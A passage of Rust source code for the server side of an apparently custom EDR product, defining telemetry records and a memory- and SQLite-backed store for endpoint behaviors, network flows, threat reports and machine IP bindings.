use axum::Json;
use axum::extract::{Path as AxumPath, Query, State};
use axum::response::IntoResponse;
use chrono::Utc;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, VecDeque};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock, RwLock};
use std::time::{Duration, Instant};

use crate::dashboard::AppState;
use crate::events::{Event, EventLog};

const MAX_STORED_BEHAVIORS: usize = 1000;
const MAX_STORED_FLOWS: usize = 3000;
const MAX_STORED_THREATS: usize = 500;
const MAX_STORED_EVENTS: usize = 2000;
const MAX_STORED_SYSTEM_REPORTS: usize = 200;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OpsSummary {
    pub ops_read: u64,
    pub ops_written: u64,
    pub ops_open: u64,
    pub bytes_read: u64,
    pub bytes_written: u64,
    pub entropy_read: f64,
    pub entropy_written: f64,
    pub files_renamed_count: usize,
    pub files_read_count: usize,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BehaviorTelemetryPayload {
    pub machine_id: String,
    pub timestamp: u64,
    pub pid: u32,
    pub gid: u64,
    pub process_name: String,
    pub exe_path: String,
    pub command_line: String,
    pub sha256: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub parent_pid: Option<u32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub parent_name: Option<String>,
    pub detection: String,
    pub source: String,
    pub risk_score: f32,
    pub indicators: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub ops_summary: Option<OpsSummary>,
    #[serde(default)]
    pub details: serde_json::Value,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StoredBehavior {
    pub id: u64,
    pub timestamp: u64,
    pub time_iso: String,
    pub machine_id: String,
    pub pid: u32,
    pub gid: u64,
    pub process_name: String,
    pub exe_path: String,
    pub command_line: String,
    pub sha256: String,
    pub parent_pid: Option<u32>,
    pub parent_name: Option<String>,
    pub detection: String,
    pub source: String,
    pub risk_score: f32,
    pub verdict: String,
    pub threat_name: Option<String>,
    pub indicators: Vec<String>,
    pub ops_summary: Option<OpsSummary>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NetworkFlowRecord {
    pub timestamp: u64,
    pub pid: u32,
    pub process_name: String,
    pub src_ip: String,
    pub src_port: u16,
    pub dst_ip: String,
    pub dst_port: u16,
    pub protocol: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub hostname: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dns_query: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub http_method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ja3: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ja3s: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StoredFlow {
    pub id: u64,
    pub timestamp: u64,
    pub time_iso: String,
    pub machine_id: String,
    pub pid: u32,
    pub process_name: String,
    pub src_ip: String,
    pub src_port: u16,
    pub dst_ip: String,
    pub dst_port: u16,
    pub protocol: String,
    pub hostname: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dns_query: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub http_method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ja3: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ja3s: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NetworkFlowBatch {
    pub machine_id: String,
    pub flows: Vec<NetworkFlowRecord>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ThreatReport {
    pub sha256: String,
    pub file_name: String,
    pub original_path: String,
    pub detection: String,
    pub source: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub pid: Option<u32>,
    #[serde(default)]
    pub details: serde_json::Value,
    #[serde(default)]
    pub machine_id: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StoredThreat {
    pub id: u64,
    pub timestamp: u64,
    pub time_iso: String,
    pub sha256: String,
    pub file_name: String,
    pub original_path: String,
    pub detection: String,
    pub source: String,
    pub pid: Option<u32>,
    #[serde(default)]
    pub machine_id: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EdrEventRecord {
    #[serde(default)]
    pub timestamp: u64,
    #[serde(default)]
    pub time_iso: String,
    #[serde(default)]
    pub event_type: String,
    #[serde(default)]
    pub pid: u32,
    #[serde(default)]
    pub process_name: String,
    #[serde(default)]
    pub exe_path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub details: Option<String>,
    #[serde(default)]
    pub raw: serde_json::Value,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EdrEventBatch {
    #[serde(default)]
    pub machine_id: String,
    #[serde(default)]
    pub events: Vec<EdrEventRecord>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StoredEdrEvent {
    pub id: u64,
    pub timestamp: u64,
    pub time_iso: String,
    pub machine_id: String,
    pub event_type: String,
    pub pid: u32,
    pub process_name: String,
    pub exe_path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub details: Option<String>,
    #[serde(default)]
    pub raw: serde_json::Value,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StoredSystemReport {
    pub id: u64,
    pub timestamp: u64,
    pub time_iso: String,
    pub machine_id: String,
    pub hostname: String,
    pub os_version: String,
    pub monitored_processes_count: usize,
    pub rootkit_findings_count: usize,
    pub payload: serde_json::Value,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StoredKillchainEvent {
    pub key: String,
    pub count: u64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub count_all: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub machines: Option<u64>,
    pub date: String,
    pub time: String,
    pub first_seen: String,
    pub last_seen: String,
    pub machine_id: String,
    pub exe: String,
    pub event: String,
    pub details: String,
    #[serde(default)]
    pub raw: serde_json::Value,
}

#[derive(Default, Clone)]
struct KillchainCache {
    shapes: u64,
    events: u64,
    machines: Vec<serde_json::Value>,
    machines_dirty: bool,
    refreshed_at: Option<Instant>,
}

fn format_killchain_machines(
    rows: Vec<(String, u64, u64, Option<String>, Option<String>)>,
) -> Vec<serde_json::Value> {
    rows.into_iter()
        .map(|(machine, shapes, events, first, last)| {
            serde_json::json!({
                "machine_id": machine,
                "shapes": shapes,
                "events": events,
                "first_seen": first,
                "last_seen": last,
            })
        })
        .collect()
}

/// One endpoint machine bound to the public (request) IP and LAN IP its telemetry
/// was last received from, plus its latest reported hostname.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct MachineEndpoint {
    #[serde(default)]
    pub machine_id: String,
    #[serde(default)]
    pub ip: String,
    #[serde(default)]
    pub local_ip: String,
    #[serde(default)]
    pub hostname: String,
    #[serde(default)]
    pub edr_version: String,
    #[serde(default)]
    pub first_seen: String,
    #[serde(default)]
    pub last_seen: String,
}

/// Optional client IP extractor: available when the router is served with
/// `into_make_service_with_connect_info`, silently absent in router unit tests.
#[derive(Debug, Clone, Default)]
pub struct ClientIp(pub Option<String>);

#[axum::async_trait]
impl<S> axum::extract::FromRequestParts<S> for ClientIp
where
    S: Send + Sync,
{
    type Rejection = std::convert::Infallible;

    async fn from_request_parts(
        parts: &mut axum::http::request::Parts,
        _state: &S,
    ) -> Result<Self, Self::Rejection> {
        let ip = parts
            .extensions
            .get::<axum::extract::ConnectInfo<std::net::SocketAddr>>()
            .map(|ci| crate::scan_server::extract_client_ip(ci.0, &parts.headers));
        Ok(ClientIp(ip))
    }
}

/// EDR version the agent reports about itself in the `X-EDR-Version` header.
pub(crate) fn edr_version_from_headers(headers: &axum::http::HeaderMap) -> Option<String> {
    headers
        .get("x-edr-version")
        .and_then(|v| v.to_str().ok())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.chars().take(64).collect())
}

/// Optional `X-EDR-Version` extractor for EDR telemetry handlers.
#[derive(Debug, Clone, Default)]
pub struct EdrVersion(pub Option<String>);

#[axum::async_trait]
impl<S> axum::extract::FromRequestParts<S> for EdrVersion
where
    S: Send + Sync,
{
    type Rejection = std::convert::Infallible;

    async fn from_request_parts(
        parts: &mut axum::http::request::Parts,
        _state: &S,
    ) -> Result<Self, Self::Rejection> {
        Ok(EdrVersion(edr_version_from_headers(&parts.headers)))
    }
}

fn machine_ip_summary(m: &MachineEndpoint) -> String {
    if m.ip.is_empty() {
        m.local_ip.clone()
    } else if m.local_ip.is_empty() || m.ip == m.local_ip {
        m.ip.clone()
    } else {
        format!("{} (LAN {})", m.ip, m.local_ip)
    }
}

fn merge_machine_field(dst: &mut String, src: String, prefer_src: bool) {
    if !src.is_empty() && (prefer_src || dst.is_empty()) {
        *dst = src;
    }
}

/// Merges a stored binding into an in-memory one without losing live updates:
/// when the stored row is older, the live fields win and the stored row only
/// fills blanks; when it is newer (or the live entry is empty), it wins.
fn merge_machine_endpoint(existing: &mut MachineEndpoint, incoming: MachineEndpoint) {
    let incoming_newer = existing.last_seen.is_empty()
        || (!incoming.last_seen.is_empty() && incoming.last_seen >= existing.last_seen);
    merge_machine_field(&mut existing.ip, incoming.ip, incoming_newer);
    merge_machine_field(&mut existing.local_ip, incoming.local_ip, incoming_newer);
    merge_machine_field(&mut existing.hostname, incoming.hostname, incoming_newer);
    merge_machine_field(
        &mut existing.edr_version,
        incoming.edr_version,
        incoming_newer,
    );
    if existing.machine_id.is_empty() {
        existing.machine_id = incoming.machine_id;
    }
    if !incoming.first_seen.is_empty()
        && (existing.first_seen.is_empty() || incoming.first_seen < existing.first_seen)
    {
        existing.first_seen = incoming.first_seen;
    }
    if incoming.last_seen > existing.last_seen {
        existing.last_seen = incoming.last_seen;
    }
}

fn non_empty_trimmed(v: Option<&str>) -> Option<String> {
    v.map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
}

fn first_public_local_ip(ip: &str) -> Option<String> {
    let trimmed = ip.trim();
    if trimmed.is_empty() {
        return None;
    }
    match trimmed.parse::<std::net::IpAddr>() {
        Ok(addr) if !addr.is_loopback() && !addr.is_unspecified() => Some(trimmed.to_string()),
        Ok(addr) if addr.is_loopback() => None,
        _ => Some(trimmed.to_string()),
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct EdrStats {
    pub total_behaviors: u64,
    pub malicious_behaviors: u64,
    pub suspicious_behaviors: u64,
    pub clean_behaviors: u64,
    pub total_flows: u64,
    pub total_threats: u64,
    #[serde(default)]
    pub total_events: u64,
    #[serde(default)]
    pub total_sysops: u64,
    #[serde(default)]
    pub total_system_reports: u64,
}

#[derive(Default)]
struct EdrStoreInner {
    next_id: u64,
    behaviors: VecDeque<StoredBehavior>,
    flows: VecDeque<StoredFlow>,
    threats: VecDeque<StoredThreat>,
    events: VecDeque<StoredEdrEvent>,
    system_reports: VecDeque<StoredSystemReport>,
    stats: EdrStats,
}

/// The live telemetry: the newest records in memory (what the dashboard polls) and,
/// when opened with [`EdrTelemetryStore::open`], every record kept in SQLite
/// (`edr_db`), read back at start and asked for searches and filters.
pub struct EdrTelemetryStore {
    inner: RwLock<EdrStoreInner>,
    killchain_cache: RwLock<KillchainCache>,
    machines: RwLock<HashMap<String, MachineEndpoint>>,
    machines_loaded: AtomicBool,
    db: Option<crate::edr_db::EdrDb>,
}

impl Default for EdrTelemetryStore {
    fn default() -> Self {
        Self::new()
    }
}

impl EdrTelemetryStore {
    /// A store that keeps only the in-memory window (nothing survives a restart).
    pub fn new() -> Self {
        Self {
            inner: RwLock::new(EdrStoreInner::default()),
            killchain_cache: RwLock::new(KillchainCache::default()),
            machines: RwLock::new(HashMap::new()),
            machines_loaded: AtomicBool::new(false),
            db: None,
        }
    }

    /// Binds a machine id to the public IP (request source) and/or LAN IP (flow
    /// source or report field) it was last seen from. Persisted in SQLite when present.
    pub fn record_machine_presence(
        &self,
        machine_id: &str,
        ip: Option<&str>,
        local_ip: Option<&str>,
        hostname: Option<&str>,
    ) {
        self.record_machine_presence_versioned(machine_id, ip, local_ip, hostname, None);
    }

    /// Like [`Self::record_machine_presence`], also binding the EDR version the
    /// agent reports about itself (`X-EDR-Version` / system report field).
    pub fn record_machine_presence_versioned(
        &self,
        machine_id: &str,
        ip: Option<&str>,
        local_ip: Option<&str>,
        hostname: Option<&str>,
        edr_version: Option<&str>,
    ) {
        let mid = machine_id.trim();
        if mid.is_empty() {
            return;
        }
        let now = Utc::now().to_rfc3339();
        let ip_clean = non_empty_trimmed(ip);
        let local_clean = non_empty_trimmed(local_ip);
        let host_clean = non_empty_trimmed(hostname);
        let version_clean = non_empty_trimmed(edr_version);
        let snapshot = {
            let mut map = self.machines.write().unwrap_or_else(|e| e.into_inner());
            let entry = map
                .entry(mid.to_string())
                .or_insert_with(|| MachineEndpoint {
                    machine_id: mid.to_string(),
                    ..MachineEndpoint::default()
                });
            if entry.machine_id.is_empty() {
                entry.machine_id = mid.to_string();
            }
            if entry.first_seen.is_empty() {
                entry.first_seen = now.clone();
            }
            if let Some(v) = ip_clean {
                entry.ip = v;
            }
            if let Some(v) = local_clean {
                entry.local_ip = v;
            }
            if let Some(v) = host_clean {
                entry.hostname = v;
            }
            if let Some(v) = version_clean {
                entry.edr_version = v;
            }
            entry.last_seen = now;
            entry.clone()
        };
        if let Some(db) = self.db.as_ref() {
            if let Err(e) = db.upsert_machine(&snapshot) {
                eprintln!("[EDR] could not store machine endpoint binding: {e}");
            }
        }
    }

    /// Loads persisted machine bindings once and merges them with any live
    /// presence recorded before the database rows were read.
    fn ensure_machines_loaded(&self) {
        if self.machines_loaded.load(Ordering::Acquire) {
            return;
        }
        let Some(db) = self.db.as_ref() else { return };
        let Ok(db_rows) = db.machines() else { return };
        {
            let mut map = self.machines.write().unwrap_or_else(|e| e.into_inner());
            for m in db_rows {
                match map.get_mut(&m.machine_id) {
                    Some(existing) => merge_machine_endpoint(existing, m),
                    None => {
                        map.insert(m.machine_id.clone(), m);
                    }
                }
            }
        }
        self.machines_loaded.store(true, Ordering::Release);
    }

    /// All known machine id -> IP bindings, most recently seen first.
    pub fn machines(&self) -> Vec<MachineEndpoint> {
        self.ensure_machines_loaded();
        let mut rows: Vec<MachineEndpoint> = self
            .machines
            .read()
            .map(|m| m.values().cloned().collect())
            .unwrap_or_default();
        rows.sort_by(|a, b| {
            b.last_seen
                .cmp(&a.last_seen)
                .then_with(|| a.machine_id.cmp(&b.machine_id))
        });
        rows
    }

    /// IP summary for a machine: request IP first, LAN IP in parentheses when both
    /// are known. Empty string when the machine has no binding yet.
    pub fn machine_ip(&self, machine_id: &str) -> String {
        let mid = machine_id.trim();
        if mid.is_empty() {
            return String::new();
        }
        self.ensure_machines_loaded();
        let g = match self.machines.read() {
            Ok(g) => g,
            Err(_) => return String::new(),
        };
        g.get(mid).map(machine_ip_summary).unwrap_or_default()
    }

    pub fn has_db(&self) -> bool {
        self.db.is_some()
    }

    /// A store backed by the SQLite history at `path`: the newest records and the
    /// totals are read back from it. When it cannot be opened the store runs in
    /// memory only, as before, and says so.
    #[cfg(test)]
    pub fn open(path: &std::path::Path) -> Self {
        Self::open_inner(path, false)
    }

    /// Opens `edr_telemetry.db` without spawning the warm-up thread yet; caller runs
    /// [`run_warmup`] on the ordered background I/O pipeline.
    pub fn open_unwarmed(path: &std::path::Path) -> Arc<Self> {
        Arc::new(Self::open_inner(path, true))
    }

    /// Loads recent lists, stats, and kill-chain summaries from SQLite without losing
    /// any live records ingested since startup, then runs a non-blocking PASSIVE WAL
    /// checkpoint.
    pub fn run_warmup(&self) {
        let Some(ref db) = self.db else { return };
        let t = Instant::now();
        fn merge_recent<T>(
            target: &mut VecDeque<T>,
            fetched: Vec<T>,
            max_len: usize,
            id_of: impl Fn(&T) -> u64,
            next_id: &mut u64,
        ) {
            let mut seen = std::collections::HashSet::with_capacity(target.len() + fetched.len());
            let mut merged = Vec::with_capacity(target.len() + fetched.len());
            for item in target.drain(..).chain(fetched.into_iter()) {
                let id = id_of(&item);
                if seen.insert(id) {
                    merged.push(item);
                }
            }
            merged.sort_unstable_by(|a, b| id_of(b).cmp(&id_of(a)));
            merged.truncate(max_len);
            if let Some(first) = merged.first() {
                *next_id = (*next_id).max(id_of(first));
            }
            *target = merged.into();
        }
        if let Ok(rows) = db.behaviors(MAX_STORED_BEHAVIORS, None, None) {
            let mut g = self.inner.write().unwrap_or_else(|e| e.into_inner());
            let mut next_id = g.next_id;
            merge_recent(
                &mut g.behaviors,
                rows,
                MAX_STORED_BEHAVIORS,
                |b| b.id,
                &mut next_id,
            );
            g.next_id = next_id;
        }
        if let Ok(rows) = db.flows(MAX_STORED_FLOWS, None) {
            let mut g = self.inner.write().unwrap_or_else(|e| e.into_inner());
            let mut next_id = g.next_id;
            merge_recent(&mut g.flows, rows, MAX_STORED_FLOWS, |f| f.id, &mut next_id);
            g.next_id = next_id;
        }
        if let Ok(rows) = db.threats(MAX_STORED_THREATS) {
            let mut g = self.inner.write().unwrap_or_else(|e| e.into_inner());
            let mut next_id = g.next_id;
            merge_recent(
                &mut g.threats,
                rows,
                MAX_STORED_THREATS,
                |x| x.id,
                &mut next_id,
            );
            g.next_id = next_id;
        }
        if let Ok(rows) = db.edr_events(MAX_STORED_EVENTS, None, None, false, None) {
            let mut g = self.inner.write().unwrap_or_else(|e| e.into_inner());
            let mut next_id = g.next_id;
            merge_recent(
                &mut g.events,
                rows,
                MAX_STORED_EVENTS,
                |ev| ev.id,
                &mut next_id,
            );
            g.next_id = next_id;
        }
        if let Ok(rows) = db.system_reports(MAX_STORED_SYSTEM_REPORTS) {
            let mut g = self.inner.write().unwrap_or_else(|e| e.into_inner());
            let mut next_id = g.next_id;
            merge_recent(
                &mut g.system_reports,
                rows,
                MAX_STORED_SYSTEM_REPORTS,
                |r| r.id,
                &mut next_id,
            );
            g.next_id = next_id;
        }
        if let Ok(stats) = db.stats() {
            let mut g = self.inner.write().unwrap_or_else(|e| e.into_inner());
            g.stats.total_behaviors = g.stats.total_behaviors.max(stats.total_behaviors);
            g.stats.malicious_behaviors =
                g.stats.malicious_behaviors.max(stats.malicious_behaviors);
            g.stats.suspicious_behaviors =
                g.stats.suspicious_behaviors.max(stats.suspicious_behaviors);
            g.stats.clean_behaviors = g
                .stats
                .total_behaviors
                .saturating_sub(g.stats.malicious_behaviors + g.stats.suspicious_behaviors);
            g.stats.total_flows = g.stats.total_flows.max(stats.total_flows);
            g.stats.total_threats = g.stats.total_threats.max(stats.total_threats);
            g.stats.total_events = g.stats.total_events.max(stats.total_events);
            g.stats.total_sysops = g.stats.total_sysops.max(stats.total_sysops);
            g.stats.total_system_reports =
                g.stats.total_system_reports.max(stats.total_system_reports);
        }
        self.ensure_machines_loaded();
        let totals = db.killchain_totals().ok();
        let machines = db.killchain_machines().ok();
        {
            let mut kc = self
                .killchain_cache
                .write()
                .unwrap_or_else(|e| e.into_inner());
            if let Some((shapes, events)) = totals {
                kc.shapes = kc.shapes.max(shapes);
                kc.events = kc.events.max(events);
            }
            if let Some(rows) = machines {
                kc.machines = format_killchain_machines(rows);
            }
            kc.refreshed_at = Some(Instant::now());
        }
        db.checkpoint_passive();
        eprintln!(
            "[EDR] telemetry warm-up finished in {:.2}s",
            t.elapsed().as_secs_f64()
        );
    }

    /// Like [`open`], but defers the full-table aggregations (`stats`,
    /// `killchain_totals`, `killchain_machines`) to a background thread so server
    /// startup is not blocked by a large `edr_telemetry.db`.
    pub fn open_deferred(path: &std::path::Path) -> Arc<Self> {
        let store = Self::open_unwarmed(path);
        if store.db.is_some() {
            let weak = Arc::downgrade(&store);
            let _ = std::thread::Builder::new()
                .name("edr-db-warm".into())
                .spawn(move || {
                    if let Some(s) = weak.upgrade() {
                        s.run_warmup();
                    }
                });
        }
        store
    }

    fn open_inner(path: &std::path::Path, defer_stats: bool) -> Self {
        let db = match crate::edr_db::EdrDb::open(path) {
            Ok(db) => db,
            Err(e) => {
                eprintln!(
                    "[EDR] telemetry history {} unavailable ({e}); keeping it in memory only",
                    path.display()
                );
                return Self::new();
            }
        };
        let mut inner = EdrStoreInner::default();
        if !defer_stats {
            match db.stats() {
                Ok(stats) => inner.stats = stats,
                Err(e) => eprintln!("[EDR] could not count the telemetry history: {e}"),
            }
        }
        if !defer_stats {
            match db.behaviors(MAX_STORED_BEHAVIORS, None, None) {
                Ok(rows) => inner.behaviors = rows.into(),
                Err(e) => eprintln!("[EDR] could not read stored behaviors: {e}"),
            }
            match db.flows(MAX_STORED_FLOWS, None) {
                Ok(rows) => inner.flows = rows.into(),
                Err(e) => eprintln!("[EDR] could not read stored flows: {e}"),
            }
            match db.threats(MAX_STORED_THREATS) {
                Ok(rows) => inner.threats = rows.into(),
                Err(e) => eprintln!("[EDR] could not read stored threats: {e}"),
            }
            match db.edr_events(MAX_STORED_EVENTS, None, None, false, None) {
                Ok(rows) => inner.events = rows.into(),
                Err(e) => eprintln!("[EDR] could not read stored EDR events: {e}"),
            }
            match db.system_reports(MAX_STORED_SYSTEM_REPORTS) {
                Ok(rows) => inner.system_reports = rows.into(),
                Err(e) => eprintln!("[EDR] could not read stored system reports: {e}"),
            }
        }
        // A record that fails to reach the database takes its id from this counter;
        // keep it past the stored ones.
        inner.next_id = [
            inner.behaviors.front().map(|b| b.id),
            inner.flows.front().map(|f| f.id),
            inner.threats.front().map(|t| t.id),
            inner.events.front().map(|e| e.id),
            inner.system_reports.front().map(|r| r.id),
        ]
        .into_iter()
        .flatten()
        .max()
        .unwrap_or(0);
        let mut kc_cache = KillchainCache::default();
        if !defer_stats {
            match db.killchain_totals() {
                Ok((shapes, events)) => {
                    kc_cache.shapes = shapes;
                    kc_cache.events = events;
                }
                Err(e) => eprintln!("[EDR] could not count kill chain totals: {e}"),
            }
            match db.killchain_machines() {
                Ok(rows) => kc_cache.machines = format_killchain_machines(rows),
                Err(e) => eprintln!("[EDR] could not read kill chain machines: {e}"),
            }
            kc_cache.refreshed_at = Some(Instant::now());
        }
        let (machines, machines_loaded): (HashMap<String, MachineEndpoint>, bool) = if defer_stats {
            (HashMap::new(), false)
        } else {
            match db.machines() {
                Ok(rows) => (
                    rows.into_iter()
                        .map(|m| (m.machine_id.clone(), m))
                        .collect(),
                    true,
                ),
                Err(e) => {
                    eprintln!("[EDR] could not read machine endpoint bindings: {e}");
                    (HashMap::new(), false)
                }
            }
        };
        Self {
            inner: RwLock::new(inner),
            killchain_cache: RwLock::new(kc_cache),
            machines: RwLock::new(machines),
            machines_loaded: AtomicBool::new(machines_loaded),
            db: Some(db),
        }
    }

    /// The record's id: its row id in the history, or the next in-memory id when
    /// there is no history (or the write failed; the record then stays live in memory).
    fn assign_id(g: &mut EdrStoreInner, written: Option<rusqlite::Result<u64>>, what: &str) -> u64 {
        match written {
            Some(Ok(id)) => {
                g.next_id = g.next_id.max(id);
                id
            }
            Some(Err(e)) => {
                eprintln!("[EDR] could not store {what} in the telemetry history: {e}");
                g.next_id += 1;
                g.next_id
            }
            None => {
                g.next_id += 1;
                g.next_id
            }
        }
    }

    pub fn add_behavior(
        &self,
        payload: BehaviorTelemetryPayload,
        verdict: String,
        threat_name: Option<String>,
    ) {
        if let Ok(mut g) = self.inner.write() {
            let time_iso = Utc::now().to_rfc3339();

            g.stats.total_behaviors += 1;
            match verdict.as_str() {
                "malicious" => g.stats.malicious_behaviors += 1,
                "suspicious" => g.stats.suspicious_behaviors += 1,
                _ => g.stats.clean_behaviors += 1,
            }

            let mut item = StoredBehavior {
                id: 0,
                timestamp: payload.timestamp,
                time_iso,
                machine_id: payload.machine_id,
                pid: payload.pid,
                gid: payload.gid,
                process_name: payload.process_name,
                exe_path: payload.exe_path,
                command_line: payload.command_line,
                sha256: payload.sha256,
                parent_pid: payload.parent_pid,
                parent_name: payload.parent_name,
                detection: payload.detection,
                source: payload.source,
                risk_score: payload.risk_score,
                verdict,
                threat_name,
                indicators: payload.indicators,
                ops_summary: payload.ops_summary,
            };

            let written = self.db.as_ref().map(|db| db.insert_behavior(&item));
            item.id = Self::assign_id(&mut g, written, "a behavior");
            g.behaviors.push_front(item);
            if g.behaviors.len() > MAX_STORED_BEHAVIORS {
                g.behaviors.pop_back();
            }
        }
    }

    pub fn add_flows(&self, machine_id: &str, flows: &[NetworkFlowRecord]) {
        if flows.is_empty() {
            return;
        }
        if let Ok(mut g) = self.inner.write() {
            let time_iso = Utc::now().to_rfc3339();
            let mut items: Vec<StoredFlow> = flows
                .iter()
                .map(|f| StoredFlow {
                    id: 0,
                    timestamp: f.timestamp,
                    time_iso: time_iso.clone(),
                    machine_id: machine_id.to_string(),
                    pid: f.pid,
                    process_name: f.process_name.clone(),
                    src_ip: f.src_ip.clone(),
                    src_port: f.src_port,
                    dst_ip: f.dst_ip.clone(),
                    dst_port: f.dst_port,
                    protocol: f.protocol.clone(),
                    hostname: f.hostname.clone(),
                    dns_query: f.dns_query.clone(),
                    url: f.url.clone(),
                    http_method: f.http_method.clone(),
                    ja3: f.ja3.clone(),
                    ja3s: f.ja3s.clone(),
                })
                .collect();
            let stored = match self.db.as_ref().map(|db| db.insert_flows(&mut items)) {
                Some(Ok(())) => true,
                Some(Err(e)) => {
                    eprintln!(
                        "[EDR] could not store {} flows in the telemetry history: {e}",
                        items.len()
                    );
                    false
                }
                None => false,
            };
            for mut item in items {
                g.stats.total_flows += 1;
                if stored {
                    g.next_id = g.next_id.max(item.id);
                } else {
                    g.next_id += 1;
                    item.id = g.next_id;
                }
                g.flows.push_front(item);
                if g.flows.len() > MAX_STORED_FLOWS {
                    g.flows.pop_back();
                }
            }
        }

        for f in flows {
            let Some(raw_url) = f.url.as_deref().map(str::trim) else {
                continue;
            };
            let lower = raw_url.to_ascii_lowercase();
            if !lower.starts_with("http://") && !lower.starts_with("https://") {
                continue;
            }
            let parsed = crate::url_intel::parse_url_parts(raw_url);
            let host = f
                .hostname
                .as_deref()
                .map(str::trim)
                .filter(|h| !h.is_empty())
                .map(|h| crate::url_intel::parse_url_parts(&format!("http://{h}")).host)
                .filter(|h| !h.is_empty())
                .or_else(|| {
                    f.dns_query
                        .as_deref()
                        .map(str::trim)
                        .filter(|h| !h.is_empty())
                        .map(|h| h.to_ascii_lowercase())
                })
                .unwrap_or(parsed.host);
            let reason = if !f.process_name.is_empty() && f.dst_port > 0 {
                format!(
                    "Observed network flow by {} (PID {}) -> {}:{}",
                    f.process_name, f.pid, f.dst_ip, f.dst_port
                )
            } else {
                format!("Observed network flow from PID {}", f.pid)
            };
            crate::url_intel::record_detailed(crate::url_intel::UrlSighting {
                url: raw_url.to_string(),
                host,
                scheme: parsed.scheme,
                port: (f.dst_port > 0).then_some(f.dst_port).or(parsed.port),
                path: parsed.path,
                query: parsed.query,
                is_ip: Some(parsed.is_ip),
                verdict: "unknown".to_string(),
                reason,
                liveness: "ACTIVE".to_string(),
                source: "edr_flow".to_string(),
                machine_id: machine_id.trim().to_string(),
                http_method: f.http_method.clone(),
                remote_ip: (!f.dst_ip.trim().is_empty()).then(|| f.dst_ip.clone()),
                action_taken: Some("observed".to_string()),
                file_name: parsed.file_name,
                file_extension: parsed.file_extension,
                process_name: (!f.process_name.trim().is_empty()).then(|| f.process_name.clone()),
                pid: (f.pid > 0).then_some(f.pid),
                ..Default::default()
            });
        }
    }

    pub fn add_threat(&self, report: &ThreatReport) {
        if let Ok(mut g) = self.inner.write() {
            g.stats.total_threats += 1;
            let time_iso = Utc::now().to_rfc3339();
            let mut item = StoredThreat {
                id: 0,
                timestamp: Utc::now().timestamp() as u64,
                time_iso,
                sha256: report.sha256.clone(),
                file_name: report.file_name.clone(),
                original_path: report.original_path.clone(),
                detection: report.detection.clone(),
                source: report.source.clone(),
                pid: report.pid,
                machine_id: report.machine_id.clone(),
            };
            let written = self.db.as_ref().map(|db| db.insert_threat(&item));
            item.id = Self::assign_id(&mut g, written, "a threat report");
            g.threats.push_front(item);
            if g.threats.len() > MAX_STORED_THREATS {
                g.threats.pop_back();
            }
        }
    }

    pub fn get_stats(&self) -> EdrStats {
        self.inner
            .read()
            .map(|g| g.stats.clone())
            .unwrap_or_default()
    }

    pub fn get_behaviors(
        &self,
        limit: usize,
        risk_filter: Option<&str>,
        q: Option<&str>,
    ) -> Vec<StoredBehavior> {
        let q_lower = q.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
        let risk_lower = risk_filter
            .map(|s| s.trim().to_lowercase())
            .filter(|s| !s.is_empty() && s != "all");

        // A filter or a search looks through the whole history; the newest records
        // alone are the in-memory window.
        let wants_history =
            q_lower.is_some() || risk_lower.is_some() || limit > MAX_STORED_BEHAVIORS;
        if let Some(db) = self.db.as_ref().filter(|_| wants_history) {
            match db.behaviors(limit, risk_lower.as_deref(), q_lower.as_deref()) {
                Ok(rows) => return rows,
                Err(e) => {
                    eprintln!("[EDR] behavior history query failed ({e}); answering from memory")
                }
            }
        }

        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };

        guard
            .behaviors
            .iter()
            .filter(|b| {
                if let Some(ref r) = risk_lower {
                    if !b.verdict.eq_ignore_ascii_case(r) {
                        return false;
                    }
                }
                if let Some(ref search) = q_lower {
                    let matches = b.process_name.to_lowercase().contains(search)
                        || b.exe_path.to_lowercase().contains(search)
                        || b.command_line.to_lowercase().contains(search)
                        || b.detection.to_lowercase().contains(search)
                        || b.machine_id.to_lowercase().contains(search)
                        || b.pid.to_string().contains(search)
                        || b.sha256.to_lowercase().contains(search);
                    if !matches {
                        return false;
                    }
                }
